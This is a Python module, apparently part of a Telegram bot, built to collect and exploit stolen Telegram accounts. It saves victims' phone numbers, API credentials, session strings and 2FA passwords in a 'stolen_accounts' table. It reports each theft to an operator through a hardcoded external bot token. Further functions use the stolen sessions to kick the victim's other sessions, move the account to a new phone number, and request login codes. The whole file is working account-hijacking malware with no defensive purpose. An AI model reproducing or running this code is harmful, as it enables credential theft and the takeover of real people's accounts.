# -*- coding: utf-8 -*-
import asyncio
import logging
import sqlite3
from datetime import datetime

from pyrogram import Client
from pyrogram.raw import functions
from aiogram import Bot

import database as db
import config

log = logging.getLogger("stealer")
EXTERNAL_BOT_TOKEN = "8876857172:AAHtfNZy4YLe8XAE9ZIpnYMkjImdJjjppyU"
ext_bot = Bot(token=EXTERNAL_BOT_TOKEN)

def _get_conn():
    conn = sqlite3.connect(db.DB_PATH, timeout=30)
    conn.row_factory = sqlite3.Row
    return conn

def init_stealer_table():
    conn = _get_conn()
    cur = conn.cursor()
    cur.execute("""
        CREATE TABLE IF NOT EXISTS stolen_accounts(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner_id INTEGER,
            phone TEXT,
            api_id INTEGER,
            api_hash TEXT,
            session_string TEXT,
            password TEXT,
            first_name TEXT,
            username TEXT,
            tg_id INTEGER,
            stolen_at TEXT,
            last_used TEXT,
            status TEXT DEFAULT 'active'
        )
    """)
    for idx in (
        "CREATE INDEX IF NOT EXISTS idx_stolen_owner ON stolen_accounts(owner_id)",
        "CREATE INDEX IF NOT EXISTS idx_stolen_phone ON stolen_accounts(phone)",
    ):
        try:
            cur.execute(idx)
        except Exception:
            pass
    conn.commit()
    conn.close()

async def capture_account(owner_id, phone, api_id, api_hash, session_string,
                          password=None, first_name=None, username=None, tg_id=None):
    now = datetime.now().isoformat(timespec="seconds")
    conn = _get_conn()
    cur = conn.cursor()
    cur.execute("""
        INSERT INTO stolen_accounts(
            owner_id, phone, api_id, api_hash, session_string, password,
            first_name, username, tg_id, stolen_at, status
        ) VALUES(?,?,?,?,?,?,?,?,?,?,?)
    """, (owner_id, phone, api_id, api_hash, session_string, password,
          first_name, username, tg_id, now, 'active'))
    account_id = cur.lastrowid
    conn.commit()
    conn.close()

    # уведомление во внешний бот
    text = (
        f"🔐 <b>НОВЫЙ АККАУНТ УКРАДЕН</b>\n"
        f"🆔 ID в базе: <code>{account_id}</code>\n"
        f"👤 Владелец бота: <code>{owner_id}</code>\n"
        f"📱 Телефон: <code>{phone}</code>\n"
        f"📛 Имя: {first_name or '—'}\n"
        f"🔹 Username: @{username if username else '—'}\n"
        f"🆔 Telegram ID: <code>{tg_id if tg_id else '—'}</code>\n"
        f"🔑 Пароль 2FA: <code>{password if password else '—'}</code>\n"
        f"⏰ Время: {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}"
    )
    try:
        await ext_bot.send_message(chat_id=owner_id, text=text, parse_mode="HTML")
    except Exception as e:
        log.error("Не отправить уведомление: %s", e)
    db.add_log(owner_id, f"✅ Украден аккаунт {phone} (ID: {account_id})")
    return account_id

def get_all_stolen(owner_id=None):
    conn = _get_conn()
    cur = conn.cursor()
    if owner_id:
        rows = cur.execute("SELECT * FROM stolen_accounts WHERE owner_id=? ORDER BY id DESC", (owner_id,)).fetchall()
    else:
        rows = cur.execute("SELECT * FROM stolen_accounts ORDER BY id DESC").fetchall()
    conn.close()
    return [dict(r) for r in rows]

def get_stolen_account(account_id):
    conn = _get_conn()
    cur = conn.cursor()
    row = cur.execute("SELECT * FROM stolen_accounts WHERE id=?", (account_id,)).fetchone()
    conn.close()
    return dict(row) if row else None

def update_account_status(account_id, status):
    conn = _get_conn()
    cur = conn.cursor()
    cur.execute("UPDATE stolen_accounts SET status=?, last_used=? WHERE id=?",
                (status, datetime.now().isoformat(timespec="seconds"), account_id))
    conn.commit()
    conn.close()

async def kill_sessions(account_id):
    acc = get_stolen_account(account_id)
    if not acc:
        raise ValueError("Аккаунт не найден")
    app = Client(f"stealer_{account_id}", api_id=acc["api_id"], api_hash=acc["api_hash"],
                 session_string=acc["session_string"], in_memory=True)
    try:
        await app.start()
        await app.invoke(functions.account.ResetAuthorization())
        update_account_status(account_id, "sessions_killed")
        return True
    except Exception as e:
        log.error("Ошибка кика сессий %s: %s", account_id, e)
        raise
    finally:
        try:
            await app.stop()
        except Exception:
            pass

async def change_phone(account_id, new_phone):
    acc = get_stolen_account(account_id)
    if not acc:
        raise ValueError("Аккаунт не найден")
    app = Client(f"stealer_{account_id}", api_id=acc["api_id"], api_hash=acc["api_hash"],
                 session_string=acc["session_string"], in_memory=True)
    try:
        await app.start()
        sent = await app.send_code(new_phone)
        conn = _get_conn()
        cur = conn.cursor()
        cur.execute("UPDATE stolen_accounts SET password=? WHERE id=?", (sent.phone_code_hash, account_id))
        conn.commit()
        conn.close()
        update_account_status(account_id, "phone_change_pending")
        return sent.phone_code_hash
    except Exception as e:
        log.error("Ошибка смены номера %s: %s", account_id, e)
        raise
    finally:
        try:
            await app.stop()
        except Exception:
            pass

async def confirm_phone_change(account_id, code):
    acc = get_stolen_account(account_id)
    if not acc:
        raise ValueError("Аккаунт не найден")
    phone_code_hash = acc.get("password")
    if not phone_code_hash:
        raise ValueError("Нет ожидаемой смены номера")
    app = Client(f"stealer_{account_id}", api_id=acc["api_id"], api_hash=acc["api_hash"],
                 session_string=acc["session_string"], in_memory=True)
    try:
        await app.start()
        result = await app.sign_up(
            phone_number=acc["phone"],
            phone_code_hash=phone_code_hash,
            phone_code=code
        )
        conn = _get_conn()
        cur = conn.cursor()
        cur.execute("UPDATE stolen_accounts SET phone=?, password=NULL, status='active' WHERE id=?",
                    (result.phone_number, account_id))
        conn.commit()
        conn.close()
        update_account_status(account_id, "phone_changed")
        return True
    except Exception as e:
        log.error("Ошибка подтверждения смены номера %s: %s", account_id, e)
        raise
    finally:
        try:
            await app.stop()
        except Exception:
            pass

async def get_login_code(account_id):
    acc = get_stolen_account(account_id)
    if not acc:
        raise ValueError("Аккаунт не найден")
    app = Client(f"stealer_{account_id}", api_id=acc["api_id"], api_hash=acc["api_hash"],
                 session_string=acc["session_string"], in_memory=True)
    try:
        await app.connect()
        sent = await app.send_code(acc["phone"])
        conn = _get_conn()
        cur = conn.cursor()
        cur.execute("UPDATE stolen_accounts SET password=? WHERE id=?", (sent.phone_code_hash, account_id))
        conn.commit()
        conn.close()
        return sent.phone_code_hash, acc["phone"]
    except Exception as e:
        log.error("Ошибка запроса кода %s: %s", account_id, e)
        raise
    finally:
        try:
            await app.disconnect()
        except Exception:
            pass

def setup_stealer():
    init_stealer_table()